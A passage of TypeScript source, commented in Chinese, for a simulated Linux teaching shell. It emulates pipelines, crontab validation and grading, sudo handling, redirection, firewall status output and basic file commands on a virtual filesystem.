      const matches = globMatch(root, cwd, token, home);
      return matches.length ? matches.join(" ") : token;
    })
    .join(" ");
}

/* ── 管道 ────────────────────────────────────────────────────
   真机的管道是「上一段的 stdout 当下一段的 stdin」，所以整条管道按文本流处理：
   第一段产出若干行文本，后面每一段都是对上一段输出的逐行变换。每一段自己也能带
   文件参数（sort FILE 等价于 cat FILE | sort）。只实现真机上最常组合的那几把工具。 */

type TextStream = string[];
type PipeResult = { lines: TextStream; action: string } | { error: ShellLine };

type PipeEnv = {
  root: FsNode;
  state: ShellState;
  effectiveUser: LinuxUser;
  home: string;
};

const PIPE_FILTER_VERBS = ["grep", "sort", "uniq", "wc", "head", "tail", "cut"];

/** history 的输出，管道里 `history | grep x` 用的也是这一份 */
const HISTORY_LINES = [
  "    1  pwd",
  "    2  ls -la",
  "    3  cd documents",
  "    4  cat notes.txt",
  "    5  grep ERROR /var/log/syslog",
];

/** 一个字符占几个字节——wc -c 要按字节数，不能按字符数 */
function byteLength(text: string): number {
  return new TextEncoder().encode(text).length;
}

/** 按字节切一段文本出来（head -c / tail -c 用的是字节，不是字符） */
function byteSlice(text: string, from: number, to: number | null): string {
  const bytes = new TextEncoder().encode(text);
  const cut = to === null ? bytes.slice(Math.max(0, bytes.length - from)) : bytes.slice(from, to);
  return new TextDecoder().decode(cut);
}

/** 把文件读成行数组；读不了就回真机那句报错 */
function fileToStream(env: PipeEnv, cmd: string, rawPath: string): PipeResult {
  const resolved = resolvePath(env.state.cwd, rawPath, env.home);
  const res = probe(env.root, resolved, env.effectiveUser, "file", env.home);
  if (res.error === "missing") return { error: linuxError(cmd, rawPath, "missing") };
  if (res.error === "denied") return { error: linuxError(cmd, rawPath, "denied") };
  if (res.error === "notfile") return { error: linuxError(cmd, rawPath, "notfile") };
  const lines = (res.node!.content || "").split("\n");
  // 文本文件末尾那个换行会 split 出一个空串，真机里它不算一行（wc -l 也不会数它）
  if (lines.length > 1 && lines[lines.length - 1] === "") lines.pop();
  return { lines, action: "pipe" };
}

/** 跑一段管道。input 为 null 表示这是第一段，必须自己产出文本 */
function pipeStage(segment: string, input: TextStream | null, env: PipeEnv): PipeResult {
  // 参数先去掉引号（真机里 shell 会把引号吃掉，grep "error" 和 grep error 是一回事）
  const tokens = segment.split(/\s+/).filter(Boolean).map((t) => t.replace(/^['"]|['"]$/g, ""));
  // ll 是 ls -la 的常用别名（.bashrc 里一般这么定义）
  if (tokens[0] === "ll") { tokens[0] = "ls"; tokens.splice(1, 0, "-la"); }
  // la 有时候也会被敲（手滑把 ls -la 打成 la）
  if (tokens[0] === "la") { tokens[0] = "ls"; tokens.splice(1, 0, "-la"); }
  const verb = tokens[0] || "";
  const args = tokens.slice(1);
  const flags = args.filter((a) => a.startsWith("-"));
  const operands = args.filter((a) => !a.startsWith("-"));
  const has = (letter: string) => flags.some((f) => f.replace(/^-+/, "").includes(letter));
  // 选项的取值可能被空格隔开（tail -n 2），所以要从整串参数里找，不能只看 flags
  const optionText = args.join(" ");
  /** 取「-n 2」「-n2」「-2」三种写法的数值 */
  const optionNumber = (letter: string): number | null => {
    const written = new RegExp(`-${letter}\\s*(\\d+)`).exec(optionText);
    if (written) return Number(written[1]);
    const legacy = /-(\d+)/.exec(optionText);
    return legacy ? Number(legacy[1]) : null;
  };

  // ── 产出文本的命令 ──
  if (verb === "cat") {
    if (!operands.length) return { error: err("cat: missing operand") };
    const lines: TextStream = [];
    for (const file of operands) {
      const stream = fileToStream(env, "cat", file);
      if ("error" in stream) return stream;
      lines.push(...stream.lines);
    }
    return { lines, action: "pipe" };
  }
  if (verb === "ps") {
    return { lines: formatProcessTable(getProcessList(env.state.services || {})).split("\n"), action: "pipe" };
  }
  if (verb === "history") return { lines: HISTORY_LINES, action: "pipe" };
  if (verb === "ls") {
    const target = operands[0] || ".";
    const resolved = resolvePath(env.state.cwd, target, env.home);
    const res = probe(env.root, resolved, env.effectiveUser, "list", env.home);
    if (res.error === "missing") return { error: linuxError("ls", target, "missing") };
    if (res.error === "denied") return { error: linuxError("ls", target, "denied") };
    if (res.error === "notdir") return { error: linuxError("ls", target, "notdir") };
    const entries = listDir(res.node!, has("a") || has("A"), has("l"), has("h"));
    // 输出被管道接走时 ls 不再是终端：真机 GNU ls 这时一行只打一个名字
    return { lines: has("l") ? formatLsLong(entries) : entries.map((e) => e.name), action: "pipe" };
  }
  // ── 防火墙：`iptables -L -n | grep DROP`、`ufw status | grep -c DENY` 这类交叉验证 ──
  if (verb === "iptables" || verb === "ufw" || verb === "firewall-cmd" || verb === "iptables-save") {
    if (verb !== "firewall-cmd" && env.effectiveUser.uid !== 0) {
      return { error: err("ERROR: You need to be root to run this script") };
    }
    if (verb === "iptables-save") return { lines: iptablesSaveLines(env.state), action: "pipe" };
    if (verb === "iptables") {
      const chain = operands.find((a) => /^(INPUT|OUTPUT|FORWARD)$/.test(a)) || "INPUT";
      if (flags.some((f) => /^-+S$/.test(f))) {
        return {
          lines: [
            `-P INPUT ${iptablesPolicy(env.state, "INPUT")}`,
            "-P FORWARD ACCEPT",
            `-P OUTPUT ${iptablesPolicy(env.state, "OUTPUT")}`,
            ...iptablesSpecLines(env.state),
          ],
          action: "pipe",
        };
      }
      return { lines: renderIptables(env.state, { numeric: has("n"), lineNumbers: operands.includes("--line-numbers") || flags.some((f) => f.includes("line-numbers")), chain }), action: "pipe" };
    }
    if (verb === "ufw") {
      const sub = operands[0] || "status";
      if (sub !== "status") return { error: err("ERROR: Invalid syntax") };
      return {
        lines: renderUfwStatus(env.state, { verbose: operands.includes("verbose"), numbered: operands.includes("numbered") }),
        action: "pipe",
      };
    }
    const fwCmd = fw(env.state);
    if (operands.includes("--state") || flags.includes("--state")) return { lines: [fwCmd.enabled ? "running" : "not running"], action: "pipe" };
    if (!fwCmd.enabled) return { error: err("FirewallD is not running") };
    if (operands.includes("--list-ports") || flags.includes("--list-ports")) return { lines: firewalldPorts(env.state, false).join(" ").split(" ").filter(Boolean), action: "pipe" };
    if (operands.includes("--list-services") || flags.includes("--list-services")) return { lines: firewalldServices(env.state, false), action: "pipe" };
    return { lines: renderFirewalldZone(env.state), action: "pipe" };
  }
  if (!PIPE_FILTER_VERBS.includes(verb)) {
    return { error: err(`bash: ${verb}: command not found`) };
  }

  // ── 过滤 / 变换：输入来自上一段，或者来自自己带的文件参数 ──
  let stream = input;
  if (stream === null) {
    // grep 的第一个非选项参数是模式，第二个才是文件；其余命令第一个就是文件
    const fileArg = verb === "grep" ? operands[1] : operands[0];
    if (!fileArg) {
      return { error: verb === "sort" ? err("sort: no input (try: cat FILE | sort)") : err(`${verb}: missing operand`) };
    }
    const file = fileToStream(env, verb, fileArg);
    if ("error" in file) return file;
    stream = file.lines;
  }

  switch (verb) {
    case "grep": {
      const pattern = operands[0];
      if (!pattern) return { error: err("usage: grep [OPTION]... PATTERN [FILE]...") };
      // 真机 PATTERN 是正则；这里把字面量里的元字符转义掉，够教学用
      const re = new RegExp(pattern.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), has("i") ? "i" : "");
      const invert = has("v");
      const hits: TextStream = [];
      stream.forEach((line, index) => {
        if (re.test(line) !== invert) hits.push(has("n") ? `${index + 1}:${line}` : line);
      });
      // 没匹配到行时真机 grep 静默退出（退出码 1），所以 hits 为空就是空输出
      return { lines: has("c") ? [`${hits.length}`] : hits, action: "pipe-grep" };
    }
    case "sort": {
      const km = /-k\s*(\d+)/.exec(optionText);
      const key = km ? Number(km[1]) : 0;
      const field = (line: string) => (key > 0 ? line.split(/\s+/)[key - 1] ?? "" : line);
      const numeric = has("n");
      let out = [...stream];
      out.sort((a, b) => {
        const x = field(a);
        const y = field(b);
        const nx = Number(x);
        const ny = Number(y);
        return numeric && !Number.isNaN(nx) && !Number.isNaN(ny) ? nx - ny : x.localeCompare(y);
      });
      if (has("r")) out.reverse();
      // -u 是「排序后去重」，去的是全部重复行，不是相邻的
      if (has("u")) out = out.filter((line, index) => index === 0 || line !== out[index - 1]);
      return { lines: out, action: "sort" };
    }
    case "uniq": {
      // 真机 uniq 只合并相邻的重复行，所以标准用法永远是先 sort 再 uniq
      const groups: { line: string; count: number }[] = [];
      for (const line of stream) {
        const last = groups[groups.length - 1];
        if (last && last.line === line) last.count += 1;
        else groups.push({ line, count: 1 });
      }
      if (has("d")) return { lines: groups.filter((g) => g.count > 1).map((g) => g.line), action: "uniq" };
      return {
        lines: groups.map((g) => (has("c") ? `${String(g.count).padStart(7)} ${g.line}` : g.line)),
        action: "uniq",
      };
    }
    case "wc": {
      const words = () => stream!.join(" ").split(/\s+/).filter(Boolean).length;
      const bytes = () => stream!.reduce((sum, line) => sum + byteLength(line) + 1, 0);
      if (has("l")) return { lines: [`${stream.length}`], action: "wc" };
      if (has("w")) return { lines: [`${words()}`], action: "wc" };
      if (has("c")) return { lines: [`${bytes()}`], action: "wc" };
      return { lines: [`  ${stream.length}  ${words()} ${bytes()}`], action: "wc" };
    }
    case "head":
    case "tail": {
      const count = optionNumber("n") ?? 10;
      return { lines: verb === "head" ? stream.slice(0, count) : stream.slice(-count), action: verb };
    }
    case "cut": {
      const dm = /-d\s*(.)/.exec(optionText);
      const fm = /-f\s*([\d,\-]+)/.exec(optionText);
      const delim = dm ? dm[1] : "\t";
      // 真机 cut 的 -f 认列表（1,3,6,7）和区间（1-3）：逐列念 /etc/passwd 靠的就是它
      const ranges = (fm ? fm[1] : "1").split(",").map((part) => {
        const [a, b] = part.split("-");
        const from = Number(a) - 1;
        return { from, to: b === undefined ? from : Number(b) - 1 };
      });
      return {
        lines: stream.map((line) => {
          const cells = line.split(delim);
          const picked: string[] = [];
          for (const r of ranges) for (let i = r.from; i <= r.to; i += 1) picked.push(cells[i] ?? "");
          return picked.join(delim);
        }),
        action: "cut",
      };
    }
  }
  return { error: err(`bash: ${verb}: command not found`) };
}

// ─── crontab：计划表住在哪、表达式怎么校验 ──────────────────────

/**
 * 定时任务结果断言：默认读「当前用户」的计划表，写了 user 就读 `-u <user>` 那份。
 * 判的是计划表文件的内容 —— 学生在 vim 里手写进去的、用 `crontab 文件` 装的，都算数。
 */
export type CrontabOutcome = {
  kind: "crontab";
  user?: string;                                          // 看谁的计划表（默认当前用户）
  absent?: boolean;                                       // 这个用户的计划表应该没有了（crontab -r）
  count?: number;                                         // 有效任务行数（注释 / 空行 / PATH= 不算）
  has?: { schedule?: string; command?: string };          // 要有这么一条任务：时间字段逐个相等 + 命令子串匹配
};

/**
 * 用户计划表的目录。真 Debian 上它是 `1730 root:crontab` —— 普通用户连 ls 都进不去，
 * 读写全靠 crontab 这个 setgid 二进制的「代理」。所以本文件里读计划表一律走 getNode，
 * 不经过 probe 的权限检查（crontab 命令本身就是那个被授权的代理）。
 */
const CRONTAB_DIR = "/var/spool/cron/crontabs";

/** 五个时间字段：官方名字、取值范围、允许的英文缩写（Vixie cron 认三字母） */
const CRON_FIELDS: { name: string; min: number; max: number; names?: Record<string, number> }[] = [
  { name: "minute", min: 0, max: 59 },
  { name: "hour", min: 0, max: 23 },
  { name: "day-of-month", min: 1, max: 31 },
  { name: "month", min: 1, max: 12, names: { jan: 1, feb: 2, mar: 3, apr: 4, may: 5, jun: 6, jul: 7, aug: 8, sep: 9, oct: 10, nov: 11, dec: 12 } },
  // 周字段 0 和 7 都是周日，缩写从 sun 开始 —— 这也是「写 8 就报 bad day-of-week」的原因
  { name: "day-of-week", min: 0, max: 7, names: { sun: 0, mon: 1, tue: 2, wed: 3, thu: 4, fri: 5, sat: 6 } },
];

/** 单个时间字段里的一个片段：星号 / 5 / 1-15 / 星号斜杠10 / 1-30/5 / mon / mon-fri，都算合法 */
function cronItemOk(item: string, spec: { min: number; max: number; names?: Record<string, number> }): boolean {
  const [range, step] = item.split("/");
  if (step !== undefined && (!/^\d+$/.test(step) || Number(step) === 0)) return false;
  if (range === "*") return true;
  const bounds = range.split("-");
  if (bounds.length > 2 || bounds.some((b) => b === "")) return false;
  return bounds.every((part) => {
    const named = spec.names?.[part.toLowerCase()];
    const value = named !== undefined ? named : (/^\d+$/.test(part) ? Number(part) : NaN);
    return Number.isFinite(value) && value >= spec.min && value <= spec.max;
  });
}

/**
 * 逐行校验计划表，返回真机 crontab 那种 `{行号, bad <字段名>}` 清单。
 * 真机是「从左往右逐字段解析，第一个不认识的位置就报它」——
 * 所以只写了 4 个字段时报的是缺的那个位置（bad day-of-week），不是笼统的 bad minute。
 */
export function crontabErrors(content: string): { line: number; error: string }[] {
  const errors: { line: number; error: string }[] = [];
  content.split("\n").forEach((raw, idx) => {
    const line = raw.trim();
    if (!line || line.startsWith("#")) return;
    // SHELL=/bin/sh、PATH=/usr/bin 这类赋值行：用户计划表里也允许，不参与时间字段校验
    if (/^[A-Za-z_][A-Za-z0-9_]*\s*=/.test(line)) return;
    const parts = line.split(/\s+/);
    for (let f = 0; f < CRON_FIELDS.length; f += 1) {
      const spec = CRON_FIELDS[f];
      const field = parts[f];
      if (field === undefined || !field.split(",").every((item) => cronItemOk(item, spec))) {
        errors.push({ line: idx + 1, error: `bad ${spec.name}` });
        return;
      }
    }
    // 五个字段对了却没有命令：真机第 6 个字段名就叫 command，报的一样是 bad command
    if (parts.length < CRON_FIELDS.length + 1) errors.push({ line: idx + 1, error: "bad command" });
  });
  return errors;
}

/** 计划表里真正生效的任务行：跳过空行 / 注释 / 变量行，每条拆成「5 个时间字段 + 命令」 */
export function crontabTasks(content: string): { schedule: string[]; command: string }[] {
  const tasks: { schedule: string[]; command: string }[] = [];
  for (const raw of content.split("\n")) {
    const line = raw.trim();
    if (!line || line.startsWith("#")) continue;
    if (/^[A-Za-z_][A-Za-z0-9_]*\s*=/.test(line)) continue;
    const parts = line.split(/\s+/);
    if (parts.length < CRON_FIELDS.length + 1) continue;
    if (crontabErrors(line).length) continue;
    tasks.push({ schedule: parts.slice(0, CRON_FIELDS.length), command: parts.slice(CRON_FIELDS.length).join(" ") });
  }
  return tasks;
}

/** 计划表的绝对路径（用户名字直接当文件名，真机就是这样） */
export function crontabPath(user: string): string {
  return `${CRONTAB_DIR}/${user}`;
}

/**
 * crontab 判题：默认看「当前用户的计划表」，写了 user 就看那个用户的。
 * 这是 crontab 版的「看结果」—— 不关心学生是 vim 里手写进去的、还是 `crontab file` 装的。
 */
export function crontabOutcomeSatisfied(state: ShellState, o: CrontabOutcome): boolean {
  const target = o.user || state.currentUser || "student";
  const node = getNode(state.linuxFs!, crontabPath(target), "/home/student");
  if (o.absent) return !node;
  if (!node || node.type !== "file") return false;
  const tasks = crontabTasks(node.content || "");
  if (o.count != null && tasks.length !== o.count) return false;
  if (o.has) {
    const want = o.has;
    const hit = tasks.some((t) => {
      if (want.schedule) {
        // 时间字段按空白归一化后逐字段比：`*/5 * * * *` 和 `*/5  *  *  *  *` 是同一回事
        const spec = want.schedule.trim().split(/\s+/);
        if (spec.length !== t.schedule.length || spec.some((f, i) => f !== t.schedule[i])) return false;
      }
      // 命令按子串比：真机里同一行可能带重定向、参数，学生写法不必和参考答案一模一样
      if (want.command && !t.command.includes(want.command)) return false;
      return true;
    });
    if (!hit) return false;
  }
  return true;
}

function executeLinux(command: string, state: ShellState): CommandResult {
  const root = state.linuxFs!;
  const user = getLinuxUser(state);
  const home = user.home;
  const vars = state.env || DEFAULT_ENV;

  // ── sudo 解析：sudo <cmd> / sudo -l / sudo -u root <cmd> ──
  let actual = command;
  let sudoTarget: string | null = null;
  let sudoList = false;
  let sudoBare = false;
  if (actual === "sudo") {
    // 光敲一个 sudo：真机打两行用法然后退出码 1，不是什么 command not found
    sudoBare = true;
    actual = "";
  } else if (actual.startsWith("sudo ")) {
    const rest = actual.slice(5).trim();
    if (rest === "-l" || rest === "--list") {
      sudoList = true;
      actual = "";
    } else if (rest.startsWith("-u ")) {
      const parts = rest.slice(3).trim().split(/\s+/);
      sudoTarget = parts[0];
      actual = parts.slice(1).join(" ");
    } else {
      sudoTarget = "root";
      actual = rest;
    }
  }
  const sudoUser: LinuxUser | null = sudoTarget
    ? (state.users?.[sudoTarget] || { ...DEFAULT_USERS.root, name: sudoTarget })
    : null;
  const effectiveUser: LinuxUser = sudoUser || user;
  const isRoot = effectiveUser.uid === 0;

  if (sudoBare) {
    return result(state, [
      err("usage: sudo -h | -K | -k | -V"),
      err("usage: sudo -v [-ABkNnS] [-g group] [-h host] [-p prompt] [-u user]"),
    ], "sudo 后面要跟一条具体命令", "terminal", "error");
  }

  if (sudoList) {
    return result(
      state,
      [
        { text: `User ${user.name} may run the following commands on ops-lab:` },
        { text: "    (ALL : ALL) ALL" },
        { text: "Matching Defaults entries for " + user.name + " on ops-lab:" },
        { text: "    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin" },
      ],
      `查看了 sudo 免密授权范围（这台教学机上 ${user.name} 免密；可切换的用户：${Object.keys(state.users || DEFAULT_USERS).join(", ")}）`,
      "identity",
      "sudo",
    );
  }

  // 通配符展开：bash 在派发之前就做完了，所以后续所有判断看到的都是真实文件名
  actual = expandGlobs(actual, root, state.cwd, home);

  // Handle pipe | —— 逐段跑文本流
  // vim 的命令模式（:wq / :%s|a|b|）整行都是 vim 的语法：里面那个 | 是 :s 的分隔符，
  // 不是 shell 管道 —— 摊成两段就变成「不认识的命令」了
  const vimCmdLine = Boolean(state.vimTarget) && actual.startsWith(":");
  if (!vimCmdLine && actual.includes("|")) {
    const segments = actual.split("|").map((s) => s.trim());
    if (segments.some((s) => !s)) {
      return result(state, [err("bash: syntax error near unexpected token `|'")], "管道语法错误", "terminal", "error");
    }
    const env: PipeEnv = { root, state, effectiveUser, home };
    let stream: TextStream | null = null;
    let action = "pipe";
    for (const segment of segments) {
      const stage = pipeStage(segment, stream, env);
      if ("error" in stage) {
        return result(state, [stage.error], `管道在 ${segment.split(/\s+/)[0]} 这一步停下来`, "terminal", "error");
      }
      stream = stage.lines;
      action = stage.action;
    }
    const out = stream || [];
    return result(
      state,
      out.map((text) => ({
        text,
        // 只有 grep 的结果才按内容上色：真机 grep 出来的 error/warn 行就该是红的
        // 用 alert 而不是 error：命中的是日志内容，不是「这条命令敲错了」
        tone: action === "pipe-grep" && /error/i.test(text) ? "alert" : action === "pipe-grep" && /warn/i.test(text) ? "warn" : "normal",
      })) as ShellLine[],
      `用管道串了 ${segments.length} 步：${segments.join("  →  ")}`,
      "terminal",
      action,
    );
  }

  // Handle redirect > and >>
  const redirectMatch = actual.match(/^(.+?)\s*(>>|>)\s*(.+)$/);
  if (redirectMatch) {
    const leftCmd = redirectMatch[1].trim();
    const op = redirectMatch[2];
    const targetFile = expandVars(redirectMatch[3].trim().replace(/^['"]|['"]$/g, ""), vars, home);
    const isAppend = op === ">>";
    const resolvedTarget = resolvePath(state.cwd, targetFile, home);

    if (leftCmd.startsWith("echo")) {
      const text = expandVars(leftCmd.replace(/^echo\s+/, "").replace(/^['"]|['"]$/g, ""), vars, home);
      const parentNode = getParentNode(root, resolvedTarget);
      if (!parentNode) return result(state, [err(`${targetFile}: No such directory`)], "目标目录不存在", "file", "error");
      if (!canWrite(parentNode.parent, effectiveUser)) return result(state, [err(`${targetFile}: Permission denied`)], "权限不足", "permissions", "error");
      const existingNode = getNode(root, resolvedTarget);
      if (existingNode && existingNode.type === "file" && !canWrite(existingNode, effectiveUser)) {
        return result(state, [err(`${targetFile}: Permission denied`)], "没有写权限", "permissions", "error");
      }
      if (existingNode && existingNode.type === "file" && isAppend) {
        existingNode.content = (existingNode.content || "") + "\n" + text;
        existingNode.size = (existingNode.content || "").length;
        existingNode.modified = new Date();
      } else if (existingNode && existingNode.type === "file") {
        existingNode.content = text;
        existingNode.size = text.length;
        existingNode.modified = new Date();
      } else {
        makeFile(root, resolvedTarget, text, effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name, 0o644);
      }
      return result(state, [], `把文本${isAppend ? "追加" : "重定向写入"}到 ${targetFile}`, "file", isAppend ? "append" : "redirect");
    }
    if (leftCmd.includes("grep")) {
      // Execute grep and redirect output to file
      // 同样要把命令名本身摘掉：grepArgs[0] 是 "grep"，关键词从它后面第一个非选项参数取，
      // 剩下的那个非选项参数才是文件名。
      const grepArgs = leftCmd.split(/\s+/).slice(1).map((a) => a.replace(/^['"]|['"]$/g, ""));
      const keyword = grepArgs.find(a => !a.startsWith("-")) || "";
      const ignoreCase = grepArgs.includes("-i");
      const filePath = grepArgs.filter(a => !a.startsWith("-") && a !== keyword)[0] || "";
      if (!keyword || !filePath) return result(state, [err("usage: grep PATTERN FILE > OUTPUT")], "grep 参数不完整", "terminal", "error");
      const resolvedPath = resolvePath(state.cwd, filePath, home);
      const srcProbe = probe(root, resolvedPath, effectiveUser, "file", home);
      if (srcProbe.error === "missing") return result(state, [linuxError("grep", filePath, "missing")], "文件不存在", "file", "error");
      if (srcProbe.error === "denied") return result(state, [linuxError("grep", filePath, "denied")], "权限不足", "permissions", "error");
      const parentNode = getParentNode(root, resolvedTarget);
      if (!parentNode || !canWrite(parentNode.parent, effectiveUser)) {
        return result(state, [err(`${targetFile}: Permission denied`)], "没有写权限", "permissions", "error");
      }
      const grepResults = grepFile(root, resolvedPath, keyword, ignoreCase, false, effectiveUser);
      const content = grepResults ? grepResults.join("\n") : "";
      makeFile(root, resolvedTarget, content, effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name, 0o644);
      return result(state, [], `把 grep 的输出重定向存成了文件 ${targetFile}`, "file", "redirect");
    }
    // iptables-save > /etc/iptables/rules.v4：手工加的 iptables 规则要存成文件才算持久化
    if (leftCmd.startsWith("iptables-save")) {
      if (!isRoot) return result(state, [err("iptables-save: Permission denied (you must be root)")], "权限不足", "permissions", "error");
      const parentNode = getParentNode(root, resolvedTarget);
      if (!parentNode) return result(state, [err(`${targetFile}: No such directory`)], "目标目录不存在", "file", "error");
      if (!canWrite(parentNode.parent, effectiveUser)) return result(state, [err(`${targetFile}: Permission denied`)], "没有写权限", "permissions", "error");
      const existingNode = getNode(root, resolvedTarget);
      if (existingNode && existingNode.type === "file" && !canWrite(existingNode, effectiveUser)) {
        return result(state, [err(`${targetFile}: Permission denied`)], "没有写权限", "permissions", "error");
      }
      const content = iptablesSaveLines(state).join("\n") + "\n";
      if (existingNode && existingNode.type === "file" && isAppend) {
        existingNode.content = (existingNode.content || "") + content;
        existingNode.size = (existingNode.content || "").length;
        existingNode.modified = new Date();
      } else if (existingNode && existingNode.type === "file") {
        existingNode.content = content;
        existingNode.size = content.length;
        existingNode.modified = new Date();
      } else {
        makeFile(root, resolvedTarget, content, effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name, 0o600);
      }
      return result(state, [], `把当前生效的防火墙规则存进了 ${targetFile}`, "firewall", "iptables-save-file");
    }
  }

  // Parse command and args（参数先去掉引号、再做 $VAR / ~ 展开，再交给具体命令）
  const [cmd0, ...rawArgs] = actual.split(/\s+/);
  // ll 是 ls -la 的常用别名（.bashrc 里一般这么定义）；la 也是手滑常见写法
  const cmd = cmd0 === "ll" || cmd0 === "la" ? "ls" : cmd0;
  const args = (cmd0 === "ll" || cmd0 === "la" ? ["-la", ...rawArgs] : rawArgs).map((a) => expandVars(a.replace(/^['"]|['"]$/g, ""), vars, home));
  const hasFlag = (flag: string) => args.includes(flag) || args.some(a => a.length > 1 && a.startsWith("-") && a.includes(flag.replace("-", "")));

  // ── pwd ──
  if (cmd === "pwd") {
    state.exitCode = 0;
    return result(state, [{ text: state.cwd }], "确认了当前工作目录", "path", "pwd");
  }

  // ── whoami ──
  if (cmd === "whoami") {
    state.exitCode = 0;
    // 带 sudo / sudo -u 时要显示「实际以谁的身份在跑」
    return result(state, [{ text: effectiveUser.name }], "确认了当前登录身份", "identity", "whoami");
  }

  // ── id：一次看清 uid / gid / 附加组 ──
  if (cmd === "id") {
    const accounts = state.users || DEFAULT_USERS;
    const groups = state.groups || DEFAULT_GROUPS;
    const gidOf = (u: LinuxUser) => Object.values(groups).find((g) => g.name === u.groups?.[0])?.gid ?? u.uid;
    const name = args[0];
    const target = name ? accounts[name] : effectiveUser;
    if (!target) return result(state, [err(`id: '${name}': no such user`)], "用户不存在", "identity", "error");
    const gid = gidOf(target);
    const memberOf = Object.values(groups)
      .filter((g) => g.members?.includes(target.name))
      .map((g) => `${g.gid}(${g.name})`)
      .join(",");
    return result(
      state,
      [{ text: `uid=${target.uid}(${target.name}) gid=${gid}(${target.groups?.[0] || target.name}) groups=${gid}(${target.groups?.[0] || target.name})${memberOf ? "," + memberOf : ""}` }],
      `查看了 ${target.name} 的 uid / gid / 所属组`,
      "identity",
      "id",
    );
  }

  // ── hostname ──
  if (cmd === "hostname") {
    return result(state, [{ text: "ops-lab-linux" }], "查看了主机名", "system", "hostname");
  }

  // ── ls ──
  if (cmd === "ls") {
    const long = hasFlag("-l");
    const all = hasFlag("-a");
    const human = hasFlag("-h");
    // -d：只显示目录自己这一行，不进去展开内容。
    // ls -ld /root 是看「这个目录本身什么权限」的标准做法，所以它不能要求进入权限。
    const dirOnly = hasFlag("-d");
    const operands = args.filter(a => !a.startsWith("-"));
    // 多个操作数（ls a b，或通配符展开后的 ls *.tar.gz）：真机按字母序逐个打印，
    // 目录先打一行「目录名:」再列内容；找不到的路径单独报 cannot access
    if (operands.length > 1) {
      const rows: ShellLine[] = [];
      let listedDir = false;
      for (const operand of [...operands].sort((a, b) => a.localeCompare(b))) {
        const target = probe(root, resolvePath(state.cwd, operand, home), effectiveUser, null, home);
        if (target.error === "missing") {
          rows.push({ text: `ls: cannot access '${operand}': No such file or directory`, tone: "error" });
          continue;
        }
        const item = target.node!;
        if (dirOnly) {
          rows.push({ text: long ? lsLongLine(item, human) : item.name + (item.type === "dir" ? "/" : "") });
          continue;
        }
        if (item.type !== "dir") {
          rows.push({ text: long ? lsLongLine(item, human) : item.name });
          continue;
        }
        if (!access(item, effectiveUser, "enter")) {
          rows.push({ text: `ls: cannot access '${operand}': Permission denied`, tone: "error" });
          continue;
        }
        if (!access(item, effectiveUser, "read")) {
          rows.push({ text: `ls: cannot open directory '${operand}': Permission denied`, tone: "error" });
          continue;
        }
        if (listedDir) rows.push({ text: "" });
        rows.push({ text: `${operand}:` });
        listedDir = true;
        const entries = listDir(item, all, long, human);
        if (long) rows.push(...formatLsLong(entries).map(text => ({ text })));
        else if (entries.length) rows.push({ text: entries.map(e => e.name).join("  ") });
      }
      return result(state, rows, `一次查看了 ${operands.length} 个路径`, long ? "permissions" : "filesystem", long ? "ls-long" : "ls");
    }
    const targetPath = operands[0] || ".";
    // 模式串没命中任何文件时 bash 会把星号原样交过来，真机 ls 的措辞就是 cannot access
    const resolvedPath = resolvePath(state.cwd, targetPath, home);
    const target = probe(root, resolvedPath, effectiveUser, null, home);
    if (target.error === "missing") {
      return result(state, [err(`ls: cannot access '${targetPath}': No such file or directory`)], "路径不存在", "filesystem", "error");
    }
    const node = target.node!;
    // 末尾一段本身是软链接时（ls -l link），要显示链接自己 "name -> target"，
    // 而不是跟过去显示目标文件 —— 真机就是这么做的。
    const lastSeg = resolvedPath.split("/").filter(Boolean).pop();
    const rawChild = lastSeg ? getNode(root, dirname(resolvedPath))?.children?.get(lastSeg) : undefined;
    if (rawChild?.type === "symlink" && lastSeg === rawChild.name && !targetPath.endsWith("/")) {
      if (long) return result(state, [{ text: lsLongLine(rawChild, human) }], `查看了软链接 ${rawChild.name} 的指向`, "permissions", "ls-long");
      return result(state, [{ text: rawChild.name }], `查看了软链接 ${rawChild.name}`, "filesystem", "ls");
    }
    if (node.type !== "dir") {
      // 单个文件：-l 打印长格式（软链接要显示指向），否则只打印名字
      if (long) return result(state, [{ text: lsLongLine(node, human) }], `查看了 ${node.name} 的详细信息`, "permissions", "ls-long");
      return result(state, [{ text: node.name }], `查看了 ${node.name}`, "filesystem", "ls");
    }
    // -d：只打目录自己这一行。真机不会因为目录不可进入就报错 —— 那正是想看的信息
    if (dirOnly) {
      return result(state, [{ text: long ? lsLongLine(node, human) : node.name + "/" }], `查看了 ${targetPath} 本身（-d 不展开里面的内容）`, "permissions", long ? "ls-long" : "ls");
    }
    // 目录：读权限才能列目录，执行权限才能进入
    if (!access(node, effectiveUser, "enter")) return result(state, [err(`ls: cannot access '${targetPath}': Permission denied`)], "权限不足", "permissions", "error");
    if (!access(node, effectiveUser, "read")) return result(state, [err(`ls: cannot open directory '${targetPath}': Permission denied`)], "目录不可读", "permissions", "error");
    const entries = listDir(node, all, long, human);
    // 真机 ls 对空目录一个字都不打（ls -a 时至少有 . 和 ..）
    if (entries.length === 0) return result(state, [], "目录为空", "filesystem", "ls");
    if (long) {
      const lines = formatLsLong(entries);
      return result(state, lines.map(l => ({ text: l })), `用长格式查看了 ${targetPath} 的文件列表${all ? "（含隐藏文件）" : ""}`, "permissions", "ls-long");
    }
    return result(state, [{ text: formatLsShort(entries) }], `查看了 ${targetPath} 的内容${all ? "（含隐藏文件）" : ""}`, "filesystem", "ls");
  }

  // ── cd ──
  if (cmd === "cd") {
    const target = args[0] || "~";
    if (target === "-") {
      const prev = state.prevCwd || home;
      const from = state.cwd;
      state.prevCwd = from;
      state.cwd = prev;
      state.exitCode = 0;
      syncPwd(state, from);
      return result(state, [{ text: pathToDisplay(state.cwd, home) }], "用 cd - 在两个目录间来回横跳", "path", "cd-dash");
    }
    const resolvedPath = resolvePath(state.cwd, target, home);
    const res = probe(root, resolvedPath, effectiveUser, "enter", home);
    if (res.error === "missing") return result(state, [err(`cd: ${target}: No such file or directory`)], "目录不存在", "path", "error");
    if (res.error === "notdir") return result(state, [err(`cd: ${target}: Not a directory`)], "不是目录", "path", "error");
    if (res.error === "denied") return result(state, [err(`cd: ${target}: Permission denied`)], "权限不足", "permissions", "error");
    const from = state.cwd;
    state.prevCwd = from;
    state.cwd = resolvedPath;
